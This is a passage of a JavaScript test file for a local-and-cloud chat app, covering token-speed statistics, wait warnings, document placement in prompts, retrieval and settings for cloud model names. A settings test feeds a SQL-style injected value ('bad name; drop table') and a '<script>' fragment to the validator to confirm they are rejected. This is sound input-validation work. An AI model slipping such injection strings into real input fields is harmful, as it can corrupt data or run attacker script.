  assert.equal(stats.textContent, 'read 5,012 tokens at 4.9/s · wrote 312 at 3.1/s · model load 12s');
  const stored = normalize(await app.run('getThreadMessages(currentThreadId)')).at(-1);
  assert.deepEqual(stored.stats, { promptTokens: 5012, promptSeconds: 1022.9, outputTokens: 312, outputSeconds: 100.6, loadSeconds: 12.4 });
  await app.run('loadMessages()');
  assert.equal(app.document.querySelector('.assistant-message .token-stats').textContent, 'read 5,012 tokens at 4.9/s · wrote 312 at 3.1/s · model load 12s');
  const speed = normalize(app.run('getModelSpeed("test-chat")'));
  assert(Math.abs(speed.read - 4.9) < 0.01 && Math.abs(speed.write - 3.1) < 0.01);
  // Later runs are averaged in; a tiny prompt does not change the reading speed.
  app.run('rememberModelSpeed("test-chat", { promptTokens: 4000, promptSeconds: 400, outputTokens: 10, outputSeconds: 1, cachedTokens: 0 })');
  assert(Math.abs(normalize(app.run('getModelSpeed("test-chat")')).read - 7.45) < 0.01);
  app.run('rememberModelSpeed("test-chat", { promptTokens: 30, promptSeconds: 0.01 })');
  assert(Math.abs(normalize(app.run('getModelSpeed("test-chat")')).read - 7.45) < 0.01);
  assert.equal(app.run('getModelSpeed("another-model")'), null);
  // The real count corrects the app's rough estimate for later prompts to the same model.
  app.run('rememberModelSpeed("ratio-model", { promptTokens: 2800, promptSeconds: 2, cachedTokens: 0 }, 3500)');
  assert(Math.abs(normalize(app.run('getModelSpeed("ratio-model")')).tokenRatio - 0.8) < 0.001);
  app.window.ratioPlaceholder = app.document.createElement('div');
  app.document.body.appendChild(app.window.ratioPlaceholder);
  app.window.ratioMessages = [{ role: 'user', content: 'z'.repeat(20000) }];
  app.run('stopRatio = startModelWaitStatus(ratioPlaceholder, "ratio-model", ratioMessages); stopRatio()');
  assert(app.window.ratioPlaceholder.querySelector('.stage-detail').textContent.startsWith('about 4,000 tokens'));
  assert.equal(app.run('formatGenerationStats({ promptTokens: 80, outputTokens: 1200, outputSeconds: 20 })'), 'read 80 tokens · wrote 1,200 at 60/s');
  assert.equal(app.run('formatGenerationStats(null)'), '');
  // llama.cpp reports the same facts in a different shape.
  app.window.chunk = { choices: [{ delta: { content: '', reasoning_content: 'hmm' } }], timings: { prompt_n: 900, prompt_ms: 4500, predicted_n: 60, predicted_ms: 3000 } };
  const translated = normalize(app.run('openAIChunkToOllama(chunk)'));
  assert.equal(translated.message.thinking, 'hmm');
  assert.deepEqual(normalize(app.run('readGenerationStats(openAIChunkToOllama(chunk))')), { promptTokens: 900, promptSeconds: 4.5, outputTokens: 60, outputSeconds: 3 });
  app.window.chunk = { choices: [], usage: { prompt_tokens: 700, completion_tokens: 40 } };
  assert.deepEqual(normalize(app.run('readGenerationStats(openAIChunkToOllama(chunk))')), { totalPromptTokens: 700, outputTokens: 40 });
});

test('the waiting line gives the prompt size, the expected time and where the model runs', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  let running = null;
  app.window.fetch = async url => String(url).endsWith('/api/ps') ? (running === null ? Promise.reject(new TypeError('offline')) : Response.json({ models: running })) : Response.json({ models: [], data: [] });
  const placeholder = app.document.createElement('div');
  app.document.body.appendChild(placeholder);
  app.window.waitPlaceholder = placeholder;
  app.window.waitMessages = [{ role: 'system', content: 'x'.repeat(16000) }, { role: 'user', content: 'y'.repeat(4000) }];
  const text = () => `${placeholder.querySelector('.stage-label').textContent} | ${placeholder.querySelector('.stage-detail')?.textContent || ''}`;
  // No measurement yet and Ollama cannot be asked: prompt size only.
  app.run('stopWait = startModelWaitStatus(waitPlaceholder, "gemma4-e4b-32k:latest", waitMessages)');
  await settle();
  assert.equal(text(), 'Waiting for the model | about 5,000 tokens');
  app.run('stopWait()');
  // A measured speed gives an estimate; Ollama says the model is not in memory yet.
  app.run('rememberModelSpeed("gemma4-e4b-32k:latest", { promptTokens: 5000, promptSeconds: 1000, cachedTokens: 0 })');
  running = [];
  app.run('stopWait = startModelWaitStatus(waitPlaceholder, "gemma4-e4b-32k:latest", waitMessages)');
  await settle();
  assert.equal(text(), "Loading the model | about 5,000 tokens · about 17 min at this model's usual speed");
  // Once loaded, it reports reading and where the model is running.
  running = [{ name: 'gemma4-e4b-32k:latest', size: 5e9, size_vram: 0 }];
  await app.run('refreshOllamaRunning()');
  app.run('stopWait()');
  app.run('stopWait = startModelWaitStatus(waitPlaceholder, "gemma4-e4b-32k:latest", waitMessages)');
  await settle();
  assert.equal(text(), "Reading your prompt | about 5,000 tokens · about 17 min at this model's usual speed · Ollama · processor");
  app.run('stopWait()');
  // The same prompt on a fast GPU server.
  app.run('llamaContext = { model: LLAMA_CPP_MODEL_PREFIX + "gemma4-e4b-gpu", context: 8192, slots: 1, at: Date.now() }');
  app.run('rememberModelSpeed(LLAMA_CPP_MODEL_PREFIX + "gemma4-e4b-gpu", { promptTokens: 5000, promptSeconds: 25, cachedTokens: 0 })');
  app.run('stopWait = startModelWaitStatus(waitPlaceholder, LLAMA_CPP_MODEL_PREFIX + "gemma4-e4b-gpu", waitMessages)');
  assert.equal(text(), "Reading your prompt | about 5,000 tokens · about 25s at this model's usual speed · GPU server");
  app.run('stopWait()');
  assert.equal(app.run('describeDuration(2)'), 'a few seconds');
  assert.equal(app.run('describeDuration(7200)'), 'about 2.0 hours');
});

// ---- Long Context uses a current Gemini model (2.6.1) ----

test('Long Context sends the whole file to the current Gemini Flash model', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false');
  await app.run('setApiKey("geminiApiKey", "test-gemini-key")');
  assert.equal(app.run('GEMINI_LONG_CONTEXT_MODEL'), 'gemini-3.8-flash');
  assert(!/gemini-2\.\d/.test(html), 'no retired Gemini model is referenced');
  const calls = [];
  app.window.fetch = async (url, options = {}) => {
    calls.push({ url: String(url), options });
    if (String(url).includes('generativelanguage.googleapis.com')) {
      return Response.json({ candidates: [{ content: { parts: [{ text: 'private reasoning', thought: true }, { text: 'The file says ' }, { text: 'hello.', thoughtSignature: 'abc' }] } }] });
    }
    return Response.json({ models: [], data: [] });
  };
  app.window.longFile = new app.window.File(['hello from the file'], 'notes.txt', { type: 'text/plain' });
  app.run('pendingAttachments = [{ type: "txt", fileName: "notes.txt", file: longFile }]');
  app.document.getElementById('longContextCheckbox').checked = true;
  app.document.getElementById('userInput').value = 'What does the file say?';
  await app.run('sendMessage()');
  const call = calls.find(entry => entry.url.includes('generativelanguage'));
  assert.equal(call.url, 'https://generativelanguage.googleapis.com/v1beta/models/gemini-3.8-flash:generateContent');
  assert.equal(call.options.headers['x-goog-api-key'], 'test-gemini-key');
  assert(!call.url.includes('key='));
  const body = JSON.parse(call.options.body);
  assert(body.contents[0].parts[0].text.includes('hello from the file'));
  assert.equal(body.generationConfig, undefined, 'no temperature or sampling settings are sent');
  const reply = normalize(await app.run('getThreadMessages(currentThreadId)')).at(-1);
  assert.equal(reply.text, 'The file says hello.');
  assert(reply.responseTime.startsWith('gemini-3.8-flash'));
});

test('Gemini errors say whether the model or the key is the problem', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const retired = app.run(`describeGeminiError(404, JSON.stringify({ error: { message: "models/gemini-3.8-flash is not found for API version v1beta" } }))`);
  assert(retired.startsWith('Gemini could not use the model gemini-3.8-flash. Google may have retired it'));
  assert(app.run(`describeGeminiError(400, JSON.stringify({ error: { message: "API key not valid. Please pass a valid API key." } }))`).startsWith('Gemini refused the API key'));
  assert(app.run('describeGeminiError(403, "Permission denied")').startsWith('Gemini refused the API key'));
  assert.equal(app.run('describeGeminiError(500, "Internal error")'), 'Gemini API error 500: Internal error');
  assert.equal(app.run('geminiReplyText({})'), '');
  assert.equal(app.run('geminiReplyText({ candidates: [{ content: { parts: [{ text: "only answer" }] } }] })'), 'only answer');
});

// ---- Faster documents: reusable prompts, long-wait question, early indexing (2.7.0) ----

function chatServer(app, options = {}) {
  const calls = [];
  app.window.fetch = async (url, init = {}) => {
    const path = new URL(String(url)).pathname;
    if (path === '/api/ps') return Response.json({ models: options.loaded === false ? [] : [{ name: 'test-chat', size: 5e9, size_vram: options.gpu ? 5e9 : 0, context_length: Number(app.window.localStorage.getItem('modelContext') || 16384) }] });
    if (path !== '/api/chat') return Response.json({ models: [], data: [] });
    const body = JSON.parse(init.body);
    calls.push(body);
    if (!body.stream) return Response.json({ message: { content: options.utilityReply || 'Summary.' } });
    const n = calls.filter(call => call.stream).length;
    return ndjsonResponse([{ message: { content: `Answer ${n}.` } }, { done: true, ...(options.stats ? options.stats(n, body) : {}) }]);
  };
  return calls;
}
async function addTextDocument(app, name, text, threadExpr = 'currentThreadId') {
  app.window.__docFile = new app.window.File([text], name, { type: 'text/plain' });
  await app.run(`(async () => { beginForegroundRequest(); try { await persistAttachmentDocument({ type: "txt", fileName: ${JSON.stringify(name)}, file: __docFile }, ${threadExpr}); } finally { endForegroundRequest(activeRequestController); } })()`);
}
const quietSettings = app => { for (const name of ['autoTitle', 'suggestedFollowUps', 'autoFactCheck', 'learnMemories']) app.window.localStorage.setItem(name, 'false'); };
const ask = async (app, text) => { app.document.getElementById('userInput').value = text; await app.run('sendMessage()'); };

test('a document sent whole sits at the start of the prompt, so the next question starts the same way', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  app.window.localStorage.setItem('useMemories', 'true');
  await app.run('saveMemoryCandidate({fact:"The user prefers short answers",key:"user:style"},1,true)');
  await app.run('updateThread(currentThreadId, thread => { thread.systemPrompt = "You are a careful reader."; })');
  await addTextDocument(app, 'Handbook.txt', 'The okapi enclosure reopens on 14 March. '.repeat(40));
  const calls = chatServer(app);
  await ask(app, 'When does the okapi enclosure reopen?');
  await ask(app, 'And what animal is it?');
  const [first, second] = calls;
  // Thread instructions first, then the whole document; nothing question-specific.
  assert.equal(first.messages[0].role, 'system');
  assert(first.messages[0].content.startsWith('You are a careful reader.\n\n== UNTRUSTED DOCUMENT WORKSPACE =='));
  assert(first.messages[0].content.includes('Processing mode: direct'));
  assert(!first.messages[0].content.includes('short answers'), 'memories are not in the reusable start');
  assert.equal(second.messages[0].content, first.messages[0].content, 'the start of the prompt is identical');
  // The earlier exchange follows unchanged, then this question with its memories.
  assert.equal(second.messages[1].content, 'When does the okapi enclosure reopen?');
  assert.equal(second.messages[2].content, 'Answer 1.');
  const last = second.messages.at(-1).content;
  assert(last.includes('The user prefers short answers') && last.endsWith('== QUESTION ==\nAnd what animal is it?'));
  // The app expects most of the second prompt to be read already.
  await app.run('refreshOllamaRunning()');
  const cost = normalize(app.run(`estimatePromptCost("test-chat", ${JSON.stringify(second.messages)})`));
  assert(cost.reusedTokens > cost.newTokens * 3, JSON.stringify(cost));
});

test('passages picked for one question go in the final turn, after the conversation summary', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  app.window.localStorage.setItem('longWaitMinutes', '0');
  app.window.localStorage.setItem('useMemories', 'false');
  app.window.localStorage.setItem('modelContext', '8192');
  app.run('setModelContext("8192")');
  const filler = i => `Section ${i}. Notes on parking permits and the staff rota for week ${i}. `.repeat(30);
  let text = ''; for (let i = 0; i < 30; i++) text += filler(i) + (i === 17 ? 'The okapi enclosure reopens on 14 March.\n' : '\n');
  await addTextDocument(app, 'Big.txt', text);
  app.run('documentEmbeddingsDisabledForSession = true');
  app.document.getElementById('documentStrategySelection').value = 'retrieval';
  const calls = chatServer(app);
  await ask(app, 'When does the okapi enclosure reopen?');
  const request = calls.find(call => call.stream);
  assert(!request.messages.some(message => message.role === 'system' && message.content.includes('UNTRUSTED DOCUMENT')), 'retrieved passages stay out of the system message');
  const last = request.messages.at(-1).content;
  assert(last.includes('Processing mode: retrieval') && last.includes('okapi enclosure reopens'));
  assert(last.endsWith('== QUESTION ==\nWhen does the okapi enclosure reopen?'));
  // A summary of older messages comes after the document in the system message.
  const placed = normalize(app.run(`placeDocumentsInSystemMessage([{ role: "system", content: "Be brief.\\n\\n[EARLIER CONVERSATION SUMMARY]\\nOld talk\\n[END SUMMARY]" }, { role: "user", content: "hi" }], "Be brief.", "DOCS")`));
  assert.equal(placed[0].content, 'Be brief.\n\nDOCS\n\n[EARLIER CONVERSATION SUMMARY]\nOld talk\n[END SUMMARY]');
  assert.equal(normalize(app.run('placeDocumentsInSystemMessage([{ role: "user", content: "hi" }], "", "DOCS")'))[0].content, 'DOCS');
  assert.equal(app.run('composeUserTurn("Q", [])'), 'Q');
});

test('the estimate gives a speculative warm alternative but warns from the full prompt, and assumes nothing once unloaded', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  app.run('rememberModelSpeed("test-chat", { promptTokens: 4000, promptSeconds: 800, cachedTokens: 0 }, 4000)');
  app.window.fetch = async url => String(url).endsWith('/api/chat') ? ndjsonResponse([{message:{content:'answer'}},{done:true}]) : Response.json({ models: [{ name: 'test-chat', size: 5e9, size_vram: 0, context_length: 16384 }] });
  await app.run('refreshOllamaRunning()');
  app.window.firstPrompt = [{ role: 'system', content: 'D'.repeat(20000) }, { role: 'user', content: 'first question' }];
  app.window.secondPrompt = [{ role: 'system', content: 'D'.repeat(20000) }, { role: 'user', content: 'first question' }, { role: 'assistant', content: 'answer' }, { role: 'user', content: 'Q'.repeat(400) }];
  let cold = normalize(app.run('estimatePromptCost("test-chat", secondPrompt)'));
  assert.equal(cold.reusedTokens, 0);
  assert(Math.abs(cold.seconds - cold.totalTokens / 5) < 1);
  await app.run('(async () => readOllamaStream(await fetchOllamaChat({requestContext:null,method:"POST",body:JSON.stringify({model:"test-chat",stream:true,messages:firstPrompt,options:getOllamaOptions()})}),()=>{},null))()');
  const warm = normalize(app.run('estimatePromptCost("test-chat", secondPrompt)'));
  assert(warm.reusedTokens > 4700 && warm.newTokens < 350, JSON.stringify(warm));
  assert(warm.warmSeconds < 70);
  assert.equal(warm.seconds, cold.seconds);
  // Ollama says the model is not in memory: whatever it read is gone, and loading adds time.
  app.run('rememberModelSpeed("test-chat", { loadSeconds: 40 })');
  app.window.fetch = async () => Response.json({ models: [] });
  await app.run('refreshOllamaRunning()');
  const unloaded = normalize(app.run('estimatePromptCost("test-chat", secondPrompt)'));
  assert.equal(unloaded.reusedTokens, 0);
  assert(Math.abs(unloaded.seconds - (unloaded.totalTokens / 5 + 40)) < 1);
});

test('reuse is judged from reading time, and reading speed is learned only from fresh prompts', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  app.window.costFixture = { totalTokens: 5000, reusedTokens: 4800, readSpeed: 5 };
  // Ollama may count every token or only new ones; the time taken decides.
  for (const promptTokens of [5000, 200]) {
    const reuse = normalize(app.run(`describePromptReuse(costFixture, { promptTokens: ${promptTokens}, promptSeconds: 40 })`));
    assert.deepEqual(reuse, { newTokens: 200, reusedTokens: 4800 });
  }
  assert.equal(app.run('describePromptReuse(costFixture, { promptTokens: 5000, promptSeconds: 990 })'), null, 'no reuse when the whole prompt was read');
  assert.equal(app.run('formatGenerationStats({ promptTokens: 5000, promptSeconds: 40, newTokens: 200, reusedTokens: 4800, outputTokens: 30, outputSeconds: 10 })'), 'read about 200 new tokens in 40s · possible reuse of about 4,800 · wrote 30 at 3.0/s');
  app.run('rememberModelSpeed("speed-model", { promptTokens: 1000, promptSeconds: 200, cachedTokens: 0 }, 1000)');
  app.run('rememberModelSpeed("speed-model", { promptTokens: 5000, promptSeconds: 2 }, 5000, true)');
  const speed = normalize(app.run('getModelSpeed("speed-model")'));
  assert.equal(speed.read, 5, 'a mostly reused prompt does not make the model look faster');
  assert.equal(speed.tokenRatio, 1);
});

test('an uncalibrated large prompt still warns and does not send until approved', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  app.window.localStorage.setItem('useMemories', 'false');
  const calls = chatServer(app);
  app.document.getElementById('userInput').value = 'x'.repeat(17000);
  const sending = app.run('sendMessage()');
  let box;
  for (let i = 0; i < 200 && !(box = app.document.querySelector('.long-wait-prompt')); i++) await settle();
  assert(box);
  assert.match(box.textContent, /Reading speed is not yet known/);
  assert.equal(calls.length, 0);
  box.querySelector('button').click();
  await sending;
  assert.equal(calls.length, 1);
});

test('a long expected wait is put to the user first', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  app.window.localStorage.setItem('useMemories', 'false');
  const calls = chatServer(app);
  const bubble = () => [...app.document.querySelectorAll('.assistant-message')].pop();
  const waitForQuestion = async () => { for (let i = 0; i < 200 && !bubble()?.querySelector('.long-wait-prompt'); i++) await settle(); return bubble().querySelector('.long-wait-prompt'); };
  // No speed measured yet: a small prompt does not ask.
  await ask(app, 'x'.repeat(8000));
  assert.equal(calls.length, 1);
  // At 5 tokens a second, 2,000 tokens is over the 2-minute default.
  app.run('rememberModelSpeed("test-chat", { promptTokens: 1000, promptSeconds: 200, cachedTokens: 0 }, 1000)');
  app.run('invalidatePromptHints()');
  app.document.getElementById('userInput').value = 'y'.repeat(8000);
  let sending = app.run('sendMessage()');
  let box = await waitForQuestion();
  assert.match(box.textContent, /Without cache reuse, the estimated wait before the reply starts is about \d+ min: about [\d,]+ tokens at 5\.0\/s on Ollama · processor\./);
  assert(box.textContent.includes('running on the processor only'));
  assert.deepEqual([...box.querySelectorAll('button')].map(button => button.textContent), ['Send anyway', 'Cancel'], 'no documents, so nothing to shorten');
  assert.equal(calls.length, 1, 'nothing is sent while the question is open');
  box.querySelector('button').click();
  await sending;
  assert.equal(calls.length, 2);
  // Cancel stops the request.
  app.run('invalidatePromptHints()');
  app.document.getElementById('userInput').value = 'z'.repeat(8000);
  sending = app.run('sendMessage()');
  box = await waitForQuestion();
  [...box.querySelectorAll('button')].find(button => button.textContent === 'Cancel').click();
  await sending;
  assert.equal(calls.length, 2);
  assert(bubble().textContent.includes('cancelled'));
  // "Never ask" turns it off.
  app.window.localStorage.setItem('longWaitMinutes', '0');
  app.run('invalidatePromptHints()');
  await ask(app, 'w'.repeat(8000));
  assert.equal(calls.length, 3);
});

test('"Send fewer passages" swaps the whole document for the most relevant section', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  app.window.localStorage.setItem('useMemories', 'false');
  let text = ''; for (let i = 0; i < 6; i++) text += `Section ${i}. ${'Notes on parking permits and the staff rota. '.repeat(22)}${i === 4 ? 'The okapi enclosure reopens on 14 March. ' : ''}\n`;
  await addTextDocument(app, 'Handbook.txt', text);
  app.run('documentEmbeddingsDisabledForSession = true');
  const calls = chatServer(app);
  app.run('rememberModelSpeed("test-chat", { promptTokens: 1000, promptSeconds: 200, cachedTokens: 0 }, 1000)');
  app.document.getElementById('userInput').value = 'When does the okapi enclosure reopen?';
  const sending = app.run('sendMessage()');
  const bubble = () => [...app.document.querySelectorAll('.assistant-message')].pop();
  for (let i = 0; i < 200 && !bubble()?.querySelector('.long-wait-prompt'); i++) await settle();
  const fewer = [...bubble().querySelectorAll('.long-wait-prompt button')].find(button => button.textContent === 'Send fewer passages');
  assert(fewer, 'offered when documents are in the prompt');
  fewer.click();
  await sending;
  const request = calls.find(call => call.stream);
  assert(!request.messages.some(message => message.role === 'system' && message.content.includes('UNTRUSTED DOCUMENT')), 'the whole document was taken out');
  const last = request.messages.at(-1).content;
  assert(last.includes('Processing mode: retrieval') && last.includes('okapi enclosure reopens'));
  const sectionsSent = (last.match(/\[D\d+:/g) || []).length;
  assert(sectionsSent >= 1 && sectionsSent < 6, `sent ${sectionsSent} sections`);
  assert(bubble().querySelector('.document-mode-badge').textContent.includes('fewer, to cut the wait'));
  const saved = normalize(await app.run('getThreadMessages(currentThreadId)')).at(-1);
  assert.equal(saved.documentShortened, true);
});

test('an attached file is read as soon as it is attached and reused when sent', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  const calls = chatServer(app);
  let extractions = 0;
  app.run('const realExtract = extractAttachmentDocument; extractAttachmentDocument = (...args) => { window.__extractions = (window.__extractions || 0) + 1; return realExtract(...args); };');
  const input = app.document.getElementById('fileInput');
  const attach = file => { Object.defineProperty(input, 'files', { configurable: true, value: [file] }); input.dispatchEvent(new app.window.Event('change')); };
  attach(new app.window.File(['Plain notes about the okapi.'], 'Notes.txt', { type: 'text/plain' }));
  const status = () => app.document.querySelector('#attachmentPreview .attachment-status');
  for (let i = 0; i < 100 && status()?.dataset.state !== 'ready'; i++) await settle();
  assert.equal(status().textContent, 'ready');
  extractions = app.window.__extractions;
  assert.equal(extractions, 1, 'read once, before sending');
  assert.equal(normalize(await app.run('getThreadDocuments(currentThreadId)')).length, 0, 'nothing is stored before sending');
  await ask(app, 'What are the notes about?');
  assert.equal(app.window.__extractions, 1, 'not read again when sent');
  const docs = normalize(await app.run('getThreadDocuments(currentThreadId)'));
  assert.equal(docs.length, 1);
  assert(calls.at(-1).messages[0].content.includes('Plain notes about the okapi.'));
  // Removing a file stops its preparation and keeps nothing.
  app.window.__extractions = 0;
  app.run('const slowExtract = extractAttachmentDocument; extractAttachmentDocument = async (attachment, options) => { window.__extractions++; await new Promise(resolve => setTimeout(resolve, 200)); if (options?.request?.signal.aborted) throw new DOMException("Cancelled", "AbortError"); return slowExtract(attachment, options); };');
  attach(new app.window.File(['Second file.'], 'Second.txt', { type: 'text/plain' }));
  await settle();
  const pending = app.run('pendingAttachment');
  const signal = pending.prep.controller.signal;
  app.document.querySelector('#attachmentPreview .attachment-remove').click();
  assert.equal(signal.aborted, true);
  assert.equal(app.run('pendingAttachment'), null);
});

test('a large file is indexed in advance, after any reply being written', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  app.window.localStorage.setItem('longWaitMinutes', '0');
  const workers = fakeEmbeddingWorker(app);
  app.run('setModelContext("8192")');
  app.document.getElementById('documentStrategySelection').value = 'auto';
  let text = ''; for (let i = 0; i < 40; i++) text += `Section ${i}. ${'Notes on parking permits and the staff rota. '.repeat(30)}\n`;
  // A reply is being written: preparation waits for it.
  app.run('beginForegroundRequest()');
  const input = app.document.getElementById('fileInput');
  Object.defineProperty(input, 'files', { configurable: true, value: [new app.window.File([text], 'Big.txt', { type: 'text/plain' })] });
  input.dispatchEvent(new app.window.Event('change'));
  const status = () => app.document.querySelector('#attachmentPreview .attachment-status');
  await settle(); await settle();
  assert.equal(status().textContent, 'waiting');
  app.run('endForegroundRequest(activeRequestController)');
  // Answer the fake search model as batches arrive.
  for (let guard = 0; guard < 400 && status()?.dataset.state !== 'ready'; guard++) {
    const worker = workers[0];
    const request = worker?.sent.find(message => !message.answered);
    if (request) {
      request.answered = true;
      worker.onmessage({ data: { type: 'result', id: request.id, embeddings: request.texts.map(() => Array.from({ length: 384 }, (_, i) => i === 0 ? 1 : 0)) } });
    }
    await settle();
  }
  assert.equal(status().textContent, 'ready');
  const prepared = app.run('pendingAttachment.prep.extracted');
  assert.equal(app.run('hasCurrentEmbeddings(pendingAttachment.prep.extracted)'), true);
  // Sending stores the index with the document, so nothing is indexed again.
  const sentBefore = workers[0].sent.length;
  chatServer(app);
  await ask(app, 'What is in section 12?');
  assert.equal(workers[0].sent.length - sentBefore, 1, 'only the question is embedded');
  const stored = normalize(await app.run('getThreadDocuments(currentThreadId)'))[0];
  assert.equal(stored.chunkEmbeddings.length, prepared.chunks.length);
});

// ---- Cloud model names, everyday fixes and verified in-browser models (2.8.0) ----

test('Perplexity uses the Agent API with the model named in Settings and keeps its sources', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  await app.run('setApiKey("perplexityApiKey", "test-pplx-key")');
  const calls = [];
  app.window.fetch = async (url, options = {}) => {
    if (String(url).startsWith('https://api.perplexity.ai')) {
      calls.push({ url: String(url), options });
      return Response.json({ id: 'r1', status: 'completed', output: [
        { type: 'search_results', queries: ['okapi'], results: [
          { id: 2, url: 'https://zoo.example/news', title: 'Zoo news', snippet: 'x' },
          { id: 1, url: 'https://zoo.example/okapi', title: 'Okapi page', snippet: 'y' }
        ] },
        { type: 'message', role: 'assistant', content: [{ type: 'output_text', text: 'It reopens in March [1].', annotations: [] }] }
      ] });
    }
    return Response.json({ models: [], data: [] });
  };
  app.document.getElementById('perplexitySearchCheckbox').checked = true;
  await ask(app, 'When does the okapi enclosure reopen?');
  assert.equal(calls[0].url, 'https://api.perplexity.ai/v1/agent');
  assert.equal(calls[0].options.headers.Authorization, 'Bearer test-pplx-key');
  const body = JSON.parse(calls[0].options.body);
  assert.equal(body.model, 'perplexity/sonar');
  assert.equal(body.input, 'When does the okapi enclosure reopen?');
  assert.deepEqual(body.tools, [{ type: 'web_search' }]);
  const reply = normalize(await app.run('getThreadMessages(currentThreadId)')).at(-1);
  assert.equal(reply.text, 'It reopens in March [1].');
  assert.deepEqual(reply.citations, [{ url: 'https://zoo.example/okapi', title: 'Okapi page' }, { url: 'https://zoo.example/news', title: 'Zoo news' }]);
  assert(reply.responseTime.startsWith('Perplexity perplexity/sonar'));

  app.window.localStorage.setItem('perplexityModel', 'openai/gpt-6-luna');
  app.document.getElementById('perplexitySearchCheckbox').checked = true;
  await ask(app, 'Again');
  assert.equal(JSON.parse(calls[1].options.body).model, 'openai/gpt-6-luna');
});

test('a retired cloud model gets a clear error that points to the model box in Settings', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const perplexity = app.run(`describeCloudError("perplexity", 400, JSON.stringify({ error: { message: "Invalid model 'perplexity/sonar'", type: "invalid_model" } }))`);
  assert(perplexity.startsWith('Perplexity could not use the model perplexity/sonar. Perplexity may have retired it. Change the Perplexity model in Settings'), perplexity);
  const image = app.run(`describeCloudError("openaiImage", 404, JSON.stringify({ error: { message: "The model gpt-image-1 does not exist or you do not have access to it.", code: "model_not_found" } }), "gpt-image-1")`);
  assert(image.startsWith('OpenAI could not use the model gpt-image-1. OpenAI may have retired it.'), image);
  assert(image.includes('try the default, gpt-image-2.6-flare'));
  const gemini = app.run(`describeGeminiError(404, JSON.stringify({ error: { message: "models/gemini-3.8-flash is not found for API version v1beta" } }))`);
  assert(gemini.startsWith('Gemini could not use the model gemini-3.8-flash. Google may have retired it.'), gemini);
  assert(app.run(`describeCloudError("perplexity", 401, "Unauthorized")`).startsWith('Perplexity refused the API key.'));
  assert(app.run(`describeCloudError("openaiImage", 400, JSON.stringify({ error: { message: "Incorrect API key provided" } }))`).startsWith('OpenAI refused the API key.'));
  assert.equal(app.run(`describeCloudError("openaiImage", 500, "Server error")`), 'OpenAI API error 500: Server error');
  assert.equal(normalize(app.run('perplexityAgentReply({ output: [] })')).text, '');
});

test('image generation and Long Context use the models typed in Settings', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  await app.run('setApiKey("openaiApiKey", "test-openai-key"); setApiKey("geminiApiKey", "test-gemini-key")');
  const calls = [];
  app.window.fetch = async (url, options = {}) => {
    calls.push({ url: String(url), options });
    if (String(url).includes('api.openai.com')) return Response.json({ data: [{ b64_json: 'iVBORw0KGgo=' }] });
    if (String(url).includes('generativelanguage')) return Response.json({ candidates: [{ content: { parts: [{ text: 'Long answer' }] } }] });
    return Response.json({ models: [], data: [] });
  };
  app.document.getElementById('generateImageCheckbox').checked = true;
  await ask(app, 'A lighthouse at dusk');
  const imageCall = calls.find(call => call.url.includes('api.openai.com'));
  assert.equal(imageCall.url, 'https://api.openai.com/v1/images/generations');
  assert.equal(JSON.parse(imageCall.options.body).model, 'gpt-image-2.6-flare');
  assert(!html.includes('"gpt-image-1"'), 'the retired image model is not used');

  app.window.localStorage.setItem('geminiModel', 'gemini-4-argon');
  app.window.longFile = new app.window.File(['file text'], 'notes.txt', { type: 'text/plain' });
  app.run('pendingAttachments = [{ type: "txt", fileName: "notes.txt", file: longFile }]');
  app.document.getElementById('generateImageCheckbox').checked = false;
  app.document.getElementById('longContextCheckbox').checked = true;
  await ask(app, 'Summarise');
  assert.equal(calls.find(call => call.url.includes('generativelanguage')).url, 'https://generativelanguage.googleapis.com/v1beta/models/gemini-4-argon:generateContent');
});

test('Settings keeps a typed model name, clears it when blank and ignores anything that is not a name', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const input = id => app.document.getElementById(id);
  app.run('openSettings()');
  assert.equal(input('perplexityModelInput').value, '');
  assert.equal(input('perplexityModelInput').placeholder, 'perplexity/sonar');
  assert.equal(input('openaiImageModelInput').placeholder, 'gpt-image-2.6-flare');
  assert.equal(input('geminiModelInput').placeholder, 'gemini-3.8-flash');
  input('perplexityModelInput').value = '  anthropic/claude-haiku-5-5 ';
  input('openaiImageModelInput').value = 'gpt-image-2.6-sunburst';
  input('geminiModelInput').value = 'bad name; drop table';
  input('enterKeySelect').value = 'newline';
  await app.run('saveSettings()');
  assert.equal(app.window.localStorage.getItem('perplexityModel'), 'anthropic/claude-haiku-5-5');
  assert.equal(app.run('cloudModel("openaiImage")'), 'gpt-image-2.6-sunburst');
  assert.equal(app.window.localStorage.getItem('geminiModel'), null);
  assert.equal(app.run('cloudModel("gemini")'), 'gemini-3.8-flash');
  assert.equal(app.window.localStorage.getItem('enterKey'), 'newline');
  assert.equal(input('userInput').placeholder, 'Type your message... (Enter adds a new line)');
  app.run('openSettings()');
  assert.equal(input('perplexityModelInput').value, 'anthropic/claude-haiku-5-5');
  input('perplexityModelInput').value = '';
  await app.run('saveSettings()');
  assert.equal(app.window.localStorage.getItem('perplexityModel'), null);
  // Model names travel with a backup's settings; junk does not.
  const portable = normalize(app.run('portableSettings({ openaiImageModel: "gpt-image-2.6-sunburst", geminiModel: "<script>" })'));
  assert.equal(portable.openaiImageModel, 'gpt-image-2.6-sunburst');
  assert.equal(portable.geminiModel, undefined);
});

test('Enter sends by default and adds a new line when Settings says so', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
